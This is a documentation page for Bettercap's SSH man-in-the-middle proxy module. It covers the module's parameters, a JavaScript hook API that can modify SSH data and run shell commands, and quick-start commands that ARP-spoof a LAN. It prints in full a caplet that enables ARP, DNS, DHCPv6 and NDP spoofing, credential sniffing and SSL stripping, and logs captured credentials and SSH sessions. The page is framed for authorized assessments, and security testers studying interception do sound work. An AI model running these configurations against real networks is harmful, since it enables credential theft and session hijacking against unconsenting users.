---
title: SSH proxy and host key verification (ssh.proxy)
description: Understand the SSH proxy trust boundary, host key changes and handling of sensitive session data during authorized lab assessments.
sidebar:
  label: ssh.proxy
---

The Bettercap SSH proxy presents its own host key. It opens a separate connection to the destination.

Session logs can include sign-in data, commands and output. Public key authentication keeps the client's private key on the client.

When used with a [spoofer](/modules/ethernet/spoofers/introduction/), SSH traffic is redirected to this proxy. The redirect covers the target port automatically.

On Linux the original destination is resolved via `SO_ORIGINAL_DST`; on macOS via the `pf` state table.

An unexpected host key change warrants independent verification with the server owner. Treat logs as sensitive, restrict access and follow a retention policy.

See the [proxy comparison](/modules/ethernet/proxies/introduction/) for protocol differences.

## How Tos

- [How to Intercept SSH and TCP Traffic](/how-to/network/intercept-ssh-tcp/)

## Commands

### `ssh.proxy on`

Start the SSH MITM proxy.

### `ssh.proxy off`

Stop the SSH MITM proxy.

## Parameters

| Parameter           | Default               | Description                                                                                                                               |
| ------------------- | --------------------- | ----------------------------------------------------------------------------------------------------------------------------------------- |
| `ssh.address`       |                       | Remote address to forward SSH connections to. Leave empty to auto-detect the original destination from the NAT table (Linux via `SO_ORIGINAL_DST`, macOS via `pf` state table). |
| `ssh.port`          | `22`                  | Remote SSH port to intercept.                                                                                                             |
| `ssh.proxy.address` | `<interface address>` | Address to bind the SSH proxy to.                                                                                                         |
| `ssh.proxy.port`    | `2222`                | Port to bind the SSH proxy to.                                                                                                            |
| `ssh.proxy.hostkey` |                       | Path to a PEM-encoded private key used as the proxy host key. If empty, an ephemeral ECDSA P-256 key is generated automatically.         |
| `ssh.proxy.script`  |                       | Path of a SSH proxy JS script.                                                                                                            |

## Scripting

The `ssh.proxy` module can be scripted using JavaScript files that may declare the following functions:

```js
// called when the script is loaded
function onLoad() {
  // ...
}

// called when data is available on an SSH channel
// sessionID: string like "1.2.3.4:12345->5.6.7.8:22[session]"
// direction: "client->server" or "server->client"
// data: ByteArray
// return: modified ByteArray, or null/undefined to keep original
function onSSHData(sessionID, direction, data) {
  log(sessionID + " " + direction + ": " + data.length + " bytes")
  // optionally modify and return the data buffer
  return data
}
```

## Builtin Functions

The JS interpreter is [limited to ES5](https://github.com/robertkrimen/otto?tab=readme-ov-file#caveat-emptor) (no for/of, typed arrays, classes... )

Scripts can use the following builtin functions.

| Function                                    | Description                                                                   |
| ------------------------------------------- | ----------------------------------------------------------------------------- |
| `readDir("/path/")`                         | Return the contents of a directory as a string array.                         |
| `readFile("/path/to/file")`                 | Return the contents of a file as a string.                                    |
| `writeFile("/path/to/file", "hello world")` | Write the string `hello world` to a file, returns `null` or an error message. |
| `log_debug("message")`                      | Log a message in the interactive session (its level will be `DEBUG`).         |
| `log_info("message")`                       | Log a message in the interactive session (its level will be `INFO`).          |
| `log_warn("message")`                       | Log a message in the interactive session (its level will be `WARNING`).       |
| `log_error("message")`                      | Log a message in the interactive session (its level will be `ERROR`).         |
| `log_fatal("message")`                      | Log a message in the interactive session (its level will be `FATAL`).         |
| `log("message")`                            | Shortcut for `log_info("message")`.                                           |
| `btoa("message")`                           | Encode a message to base64.                                                   |
| `atob("bWVzc2FnZQ==")`                      | Decode a message from base64.                                                 |
| `env("iface.ipv4")`                         | Read a variable.                                                              |
| `env("foo", "bar")`                         | Set a variable.                                                               |
| `run("command")`                            | Execute a shell command and return the output as a string.                    |
| `fileExists("/path/to/file")`               | Return `true` if the file exists, otherwise `false`.                          |
| `loadJSON("/path/to/file.json")`            | Load and parse a JSON file, returns a JS object.                              |
| `saveJSON("/path/to/file.json", object)`    | Serialize and save a JS object as JSON to the specified file.                 |
| `saveToFile("/path.txt", "data")`           | Save raw string data to a file.                                               |
| `onEvent("event.tag", callback)`            | Register a JS callback for the given session event tag.                       |
| `removeEventListener("event.tag")`          | Remove a previously registered event listener for the given tag.              |
| `addSessionEvent("tag", data)`              | Trigger a session event from within the script with a custom tag and payload. |

## Examples

### Quick start - intercept all SSH traffic on the LAN

Enable full-duplex ARP spoofing and start the proxy. The original destination is resolved automatically per connection (Linux via `SO_ORIGINAL_DST`, macOS via `pf` state table):

```bash
set arp.spoof.fullduplex true

set ssh.port       22
set ssh.proxy.port 2222

ssh.proxy on
arp.spoof on
```

### Quick start - intercept SSH to a single host

```bash
set ssh.address    192.168.1.10
set ssh.port       22
set ssh.proxy.port 2222

ssh.proxy on
arp.spoof on
```

### Full MITM caplet (`sshproxy.cap`)

The `sshproxy.cap` caplet ships with Bettercap and activates every spoofer and proxy. It covers network interception on IPv4 and IPv6 with SSH MITM.

**Usage:**

```bash
sudo bettercap -caplet sshproxy.cap
# override the target subnet:
sudo bettercap -caplet sshproxy.cap -eval "set arp.spoof.targets 192.168.1.0/24"
```

> **Note:** Run as root, with all features on Linux. On macOS `packet.proxy` is unavailable and NDP/DHCPv6 have limited support.

```bash
# sshproxy.cap - Comprehensive MITM caplet
#
# Activates every available spoofer and proxy to perform
# full network interception on both IPv4 and IPv6 with SSH MITM.

# ===========================================================
# 1. NETWORK DISCOVERY
#    net.recon reads the ARP cache; net.probe actively sends
#    UDP probes (NBNS, mDNS, UPnP, WSD) to find every host.
# ===========================================================
set net.probe.nbns     true
set net.probe.mdns     true
set net.probe.upnp     true
set net.probe.wsd      true
set net.probe.throttle 10

net.recon on
net.probe on

# ===========================================================
# 2. CREDENTIAL SNIFFER
#    Passive sniffing for cleartext credentials (HTTP, FTP,
#    NTLM, Kerberos, etc.) flowing through us.
# ===========================================================
set net.sniff.verbose false
set net.sniff.local   false
net.sniff on

# ===========================================================
# 3. ARP SPOOFING (IPv4)
#    Full-duplex: poison both victim AND gateway ARP caches.
#    Targets the entire subnet by default; override with:
#      set arp.spoof.targets 192.168.1.50,192.168.1.51
# ===========================================================
set arp.spoof.fullduplex true
set arp.spoof.internal   true

# ===========================================================
# 4. DNS SPOOFING
#    Respond to DNS queries with our address. By default
#    answers all queries (dns.spoof.all true). Set specific
#    domains with dns.spoof.domains if you want targeted use.
# ===========================================================
set dns.spoof.all true
set dns.spoof.ttl 1024

# ===========================================================
# 5. DHCPv6 SPOOFING (IPv6)
#    Reply to DHCPv6 solicitations to inject ourselves as
#    the DNS server for IPv6 clients (mitm6-style attack).
# ===========================================================
set dhcp6.spoof.domains microsoft.com, google.com, facebook.com, apple.com, twitter.com, github.com

# ===========================================================
# 6. NDP SPOOFING (IPv6)
#    Send spoofed Neighbor Advertisements and Router
#    Advertisements on IPv6 networks. Set ndp.spoof.targets
#    for specific victims, or leave empty for RA-only attack.
# ===========================================================
set ndp.spoof.prefix          d00d::
set ndp.spoof.prefix.length   64
set ndp.spoof.router_lifetime 10

# ===========================================================
# 7. HTTP PROXY with SSL STRIP
#    Intercept HTTP traffic and attempt to downgrade HTTPS
#    links to HTTP (sslstrip). JS injection is available via
#    http.proxy.injectjs if needed.
# ===========================================================
set http.proxy.sslstrip true

# ===========================================================
# 8. HTTPS PROXY
#    Intercept HTTPS traffic with on-the-fly certificate
#    generation. Victims will see certificate warnings unless
#    you install the CA cert on their machines.
# ===========================================================
set https.proxy.sslstrip true

# ===========================================================
# 9. SSH MITM PROXY
#    Intercept all SSH (port 22) traffic. The proxy presents
#    its own host key, captures plaintext credentials, and
#    logs all session data (commands, output) to stdout.
#    On Linux the original destination is auto-detected via
#    SO_ORIGINAL_DST; on macOS via pf state table lookup.
# ===========================================================
# ssh.address is left empty - auto-detect destination per connection
set ssh.port       22
set ssh.proxy.port 2222

# ===========================================================
# 10. ACTIVATE EVERYTHING
#     Order matters: start proxies first so the firewall
#     redirections are in place before spoofers push traffic
#     through us.
# ===========================================================
http.proxy  on
https.proxy on
ssh.proxy   on

arp.spoof   on
dns.spoof   on
dhcp6.spoof on
ndp.spoof   on

# The event stream is auto-started and will print all
# captured credentials, SSH session logs, and module events
# to stdout in real-time.
```

## How the SSH proxy works

The **ssh.proxy** module acts as a server for the connecting SSH client. It presents its own host key during the handshake.

The proxy then opens a separate SSH connection to the real destination. The client and server never share one direct connection.

Because each side sees a separate connection, the proxy can inspect traffic between them. That is why it is called an SSH MITM proxy.

Session logs can hold sign-in data, commands, and output. Treat those logs as sensitive records.

## Host key behavior

A client checks the host key when it connects. An unexpected host key change can warn the user or stop the session.

The proxy uses its own host key for the client side. Set `ssh.proxy.hostkey` to a PEM encoded private key file.

If that setting is empty, Bettercap creates an ephemeral key. The generated key is ECDSA P-256 and lasts for the run.

The client trusts the proxy key only if it accepts that key. Some clients show a warning for a new host key.

An unexpected host key change warrants verification with the server owner. It may point to a proxy or to a real server change.

## Routing traffic to the proxy

The proxy binds to `ssh.proxy.address` and `ssh.proxy.port`. The default proxy port is `2222`.

The `ssh.port` setting selects the remote SSH port to intercept. Its default value is `22`.

A spoofer redirects matching SSH traffic to this proxy. The locally bound proxy address and port receive that traffic.

On Linux the original destination comes from `SO_ORIGINAL_DST`. On macOS the original destination comes from the `pf` state table.

That lookup lets one proxy follow many destinations. You can also set `ssh.address` to a fixed remote address.

Leave `ssh.address` empty to use destination auto detection. Fill it to forward every connection to one host.

## Choosing settings

Set `ssh.proxy.port` to a free local port. The default `2222` must be free on the bind address.

Check `ssh.proxy.address` when the host has several interfaces. Bind to the interface that receives redirected traffic.

Set `ssh.proxy.hostkey` when clients need a stable key. A stable key avoids a new warning on each restart.

Leave `ssh.proxy.hostkey` empty for a short test. The ephemeral key is generated automatically.

Use `ssh.port` to match the service port on the target hosts. Change it only when the target SSH service uses another port.

Set `ssh.address` when the test targets one host. Use destination lookup when traffic spans several hosts.

## Proxy scripts

Set `ssh.proxy.script` to a JavaScript script path. The module loads the script when it starts.

A script may declare an `onLoad` function. The module calls it when the script loads.

A script may declare an `onSSHData` function. The module calls it when an SSH channel has data.

The call receives a session ID, a direction, and the data buffer. The session ID describes the source and target pair.

The direction is either `client->server` or `server->client`. The data argument is a byte array.

Return the data buffer to keep the same bytes. Return a modified buffer to change the data flow.

Return null or undefined to keep the original data. The example logs the session and returns the buffer.

The interpreter is limited to ES5, so modern syntax is unavailable. Avoid features such as `for/of`, typed arrays, or classes.

## Builtin helpers

Scripts can call the listed builtin functions. They cover file access, logging, encoding, variables, commands, and events.

`readFile` and `writeFile` read and write string data. `readDir` lists a directory as a string array.

`log`, `log_debug`, `log_info`, `log_warn`, `log_error`, and `log_fatal` write session messages. They set different message levels.

`btoa` and `atob` encode and decode base64 text. `env` reads or sets a variable.

`run` executes a shell command and returns its output. `fileExists` checks whether a path exists.

`loadJSON` and `saveJSON` handle JSON files. `saveToFile` writes raw string data to a file.

Event helpers include `onEvent`, `removeEventListener`, and `addSessionEvent`. They connect scripts to session event tags.

## Running the quick starts

The first quick start intercepts all SSH traffic on the LAN. It sets full duplex ARP spoofing and starts the proxy.

It sets `ssh.port` to `22` and `ssh.proxy.port` to `2222`. It leaves `ssh.address` empty for destination lookup.

The second quick start targets one host. It sets `ssh.address` to `192.168.1.10`.

Both examples start `ssh.proxy` before `arp.spoof`. Keep that order so redirection is ready first.

The full `sshproxy.cap` caplet starts proxies before spoofers. That order lets firewall redirections exist before traffic arrives.

Run the caplet as root with the shown command. Use the `-eval` form to override a setting such as the target subnet.

On Linux all features work. On macOS `packet.proxy` is unavailable and NDP or DHCPv6 support is limited.

## Practical notes

Start with one target and one port during a first test. A narrow scope makes the proxy log easier to read.

Watch the event stream after the client connects. The log shows whether the handshake reached the proxy.

Confirm the proxy host key before you test a client. A key mismatch can stop the session early.

Use a fixed host key file for repeatable tests. The same key avoids repeated client trust prompts.

Keep script logic small and simple. A small script is easier to debug with the session log.

Log only the fields you need in a script. Session data may contain private values.

Check the bind address and port before starting. A busy port prevents the proxy from opening its listener.

Stop the proxy and spoofer when the test ends. Then confirm that client traffic returns to normal.

## Common failure modes

A client may reject the proxy host key. Check the key file and the client trust state.

No traffic may reach the proxy. Check the spoofer and the target port setting.

The original destination lookup may fail. Check the platform table and the destination path.

A script may fail to load. Check the file path and the ES5 syntax limits.

A script may return the wrong data type. Return a byte array, null, or undefined as documented.

A busy proxy port can block startup. Choose a free port and update the setup.

A log may expose sensitive session data. Restrict access and apply a retention policy.

An unexpected host key change needs independent verification. Compare the key with the server owner records.

## Related views

Read the [proxy comparison](/modules/ethernet/proxies/introduction/) for other proxy types. It covers protocol differences.

Read the [spoofer introduction](/modules/ethernet/spoofers/introduction/) for redirect setup. It explains how traffic reaches a proxy.

Read the [How To](/how-to/network/intercept-ssh-tcp/) for a full example. It shows SSH and TCP interception steps.
